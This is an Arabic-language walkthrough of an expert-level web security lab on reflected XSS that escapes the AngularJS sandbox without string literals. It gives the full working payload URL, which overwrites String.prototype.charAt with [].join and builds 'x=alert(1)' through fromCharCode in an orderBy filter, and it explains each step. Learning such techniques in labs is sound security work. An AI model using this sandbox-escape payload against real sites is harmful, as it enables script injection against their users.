# شرح شامل: Reflected XSS with AngularJS Sandbox Escape without Strings

## السياق

ده لاب بمستوى **Expert** — الأصعب في سلسلة لابات الـ AngularJS. هنا AngularJS بيُستخدم بطريقة غير معتادة بحيث:

1. دالة **`$eval` غير متاحة** (التقنية الكلاسيكية اللي استخدمناها قبل كده بـ `constructor.constructor('alert(1)')()` مش هتنفع)
2. **مش مسموح لك تستخدم أي string literals** خالص (يعني مش هتقدر تكتب `'alert(1)'` بالـ quotes مباشرة)

## الحل الكامل الموثّق

https://YOUR-LAB-ID.web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1

## تفكيك الفكرة بالتفصيل

الاستغلال بيستخدم toString() عشان ينشئ string من غير استخدام أي quotes. بعدين بياخد الـ String prototype وبيعمل overwrite لدالة charAt لكل الـ strings. ده بشكل فعّال بيكسر الـ AngularJS sandbox.

### الخطوة 1: كسر الـ Sandbox

```
toString().constructor.prototype.charAt=[].join
```

- `toString()` بتُستخدم كحيلة لإنشاء قيمة من نوع string **بدون كتابة أي quote literal**
- `.constructor` بيوصلنا لدالة الـ `String` constructor
- `.prototype.charAt=[].join` بيستبدل دالة `charAt` الأصلية (الخاصة بكل الـ strings في الصفحة) بدالة `[].join` — وده بالتحديد ما بيكسر آلية الحماية الداخلية (sandbox) بتاعة AngularJS، لأن AngularJS بيعتمد داخليًا على `charAt` في عملية الفحص الأمني بتاعته.

### الخطوة 2: بناء الـ Payload الفعلي بدون Quotes

بعد كده، array بيتبعت لفلتر orderBy. وبعدين بنحدد الـ argument بتاع الفلتر برضو باستخدام toString() عشان ننشئ string والـ String constructor property. في الآخر، بنستخدم دالة fromCharCode عشان نولّد الـ payload بتحويل character codes لـ string اسمه x=alert(1).

```
[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```

- `fromCharCode(120,61,97,108,101,114,116,40,49,41)` بيحوّل الأرقام دي (كل رقم كود حرف ASCII) للنص **`x=alert(1)`** — من غير ما نحتاج نكتب أي حرف منهم كـ literal
- بما إن `charAt` اتكسرت في الخطوة الأولى، AngularJS **مش هيرفض** الكود ده زي ما كان بيعمل عادةً

وبما إن دالة charAt اتبدّلت، AngularJS هيسمح بالكود ده، في الحالة الطبيعية مكنش هيسمح بيه.

## جدول فك ترميز الأرقام (لو حابب تفهم بالظبط)

|الكود|الحرف|
|---|---|
|120|x|
|61|=|
|97|a|
|108|l|
|101|e|
|114|r|
|116|t|
|40|(|
|49|1|
|41|)|

مجمّعين، الناتج: `x=alert(1)`

## خطوات التنفيذ

1. انسخ الرابط الكامل، واستبدل `YOUR-LAB-ID` بـ domain الـ lab الحقيقي عندك
2. افتحه مباشرة في المتصفح (أو ابعته للضحية عن طريق الـ Exploit Server)
3. الصفحة هتنفذ التسلسل: كسر الـ sandbox أولاً، ثم بناء وتنفيذ `alert(1)` باستخدام الكود المُولَّد من `fromCharCode`

## ليه اللاب ده بالذات صعب جدًا

- **بدون `$eval`**: التقنية الأساسية اللي استخدمناها في لاب الـ AngularJS الأسهل (`constructor.constructor('alert(1)')()`) معتمدة بشكل غير مباشر على آليات مشابهة لـ `$eval`، فمفيش طريقة مباشرة نستدعي بيها كود تعسفي
- **بدون أي quotes**: يعني مينفعش تكتب أي نص كـ `'alert(1)'` مباشرة — كل string لازم يتولّد ديناميكيًا عن طريق `toString()` و`fromCharCode()`

## الدرس المستفاد

> **حماية الـ sandbox بتاعة أي framework (زي AngularJS) مبنية على افتراض معين لسلوك الكود — ولو المهاجم قدر "يكسر" دالة أساسية بيعتمد عليها الفحص الأمني نفسه (زي `charAt`)، الحماية كلها بتنهار من الأساس، حتى لو منعت كل الطرق المباشرة (quotes، `$eval`).**

هذه التقنية توضح مستوى متقدم من "sandbox escape" — بدلًا من محاولة تجاوز الفلتر، المهاجم يهاجم **الآلية الداخلية للفحص نفسها**.
